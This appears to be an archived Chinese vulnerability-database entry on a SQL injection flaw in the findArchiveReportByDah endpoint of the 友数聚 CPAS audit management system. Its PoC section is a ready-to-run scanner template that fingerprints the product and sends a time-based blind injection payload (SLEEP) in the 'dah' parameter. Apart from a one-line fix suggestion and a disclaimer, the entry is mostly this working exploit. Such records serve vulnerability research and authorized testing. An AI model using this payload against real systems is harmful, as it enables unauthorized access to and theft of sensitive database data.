---
title: 友数聚 findArchiveReportByDah 存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 友数聚
published: '2025-09-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10229.html
biupoc_url: https://poc.biu.life/ti/ZxT81q5UyL1IUej369zIViBSJS0V43DNHTJcthejZohdzmDVJE88QmSAphKhY62ijZZS51q3lEJUrwNqqWAO2Pfd36mVRzWiiZnDu4uH0Q6R
references:
- https://ddpoc.com/DVB-2025-10229.html
- https://www.gm7.org/archives/32778
- https://cve.imfht.com/poc_detail/2a69f7a6f8ec67d4a8981b8b8413063950bf6ecd
- https://ddpoc.com/DVB-2024-8647.html
---

# 友数聚 findArchiveReportByDah 存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZxT81q5UyL1IUej369zIViBSJS0V43DNHTJcthejZohdzmDVJE88QmSAphKhY62ijZZS51q3lEJUrwNqqWAO2Pfd36mVRzWiiZnDu4uH0Q6R) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：友数聚
- **收录日期**：2025-09-23
- **PoC 状态**：Public

## 描述

友数聚平台在/findArchiveReportByDah接口处未能正确处理传入参数导致sql注入，攻击者可以通过该漏洞获取数据库敏感信息。

## PoC

```http
detail:
  ID: 10229
  Author: iSee857
  Name: 友数聚 findArchiveReportByDah 存在sql注入漏洞
  Description: 友数聚CPAS审计管理系统V4是友数聚科技有限公司（用友集团成员企业）开发的一款审计软件产品，它是CPAS审计信息系统的一个重要组成部分。友数聚平台在/findArchiveReportByDah接口处未能正确处理传入参数导致sql注入，攻击者可以通过该漏洞获取数据库敏感信息。
  Identifier:
    DVB: DVB-2025-10229
  VulnClass:
  - SQL注入
  Category:
  - 应用服务
  Manufacturer: 北京友数聚科技有限公司
  Product: CPAS审计管理系统
  Type: 1
  Status: 1
  Scanable: 1
  Level: 3
  Risk: 2
  DisclosureDate: '2025-09-23'
  AddDate: '2025-09-23'
  UpdateDate: '2025-09-24'
  Region: 中国大陆
  Is0day: false
  Expertmodel: false
  IncludeExp: false
  Weakable: false
  IsXc: false
  IsCommon: false
  IsCallBack: false
  Condition: body="/cpasm4/static/cap/font/iconfont.css"
  Solutions:
  - 接口参数进行预编译
  PluginType: yaml
  Finger:
  - Manufacturer: 北京友数聚科技有限公司
    Product: CPAS审计管理系统
    ProductDescription: 友数聚CPAS审计管理系统V4是友数聚科技有限公司（用友集团成员企业）开发的一款审计软件产品，它是CPAS审计信息系统的一个重要组成部分。
    Category: 应用服务
    Type: 1
    Condition: body="/cpasm4/static/cap/font/iconfont.css"
    IsXc: false
    Region: 中国大陆
poc:
  relative: req0 && req1
  session: false
  requests:
  - method: POST
    timeout: 10
    path: /cpasm4/cpasList/findArchiveReportByDah
    headers:
      Content-Type: application/x-www-form-urlencoded
    data: dah=0' AND (SELECT 6451 FROM (SELECT(SLEEP(2)))oufm) AND 'lRBm'='lRBm
    follow_redirects: false
    matches: (code.eq("200") && body.contains("total") && time.egt("6"))
  - method: POST
    timeout: 10
    path: /cpasm4/cpasList/findArchiveReportByDah
    headers:
      Content-Type: application/x-www-form-urlencoded
    data: dah=0
    follow_redirects: false
    matches: (code.eq("200") && time.elt("5"))
```

独立文件：[`pocs/2025/2025_友数聚-findarchivereportbydah-存在sql注入漏洞.http`](../../pocs/2025/2025_友数聚-findarchivereportbydah-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10229.html
- https://ddpoc.com/DVB-2025-10229.html
- https://www.gm7.org/archives/32778
- https://cve.imfht.com/poc_detail/2a69f7a6f8ec67d4a8981b8b8413063950bf6ecd
- https://ddpoc.com/DVB-2024-8647.html
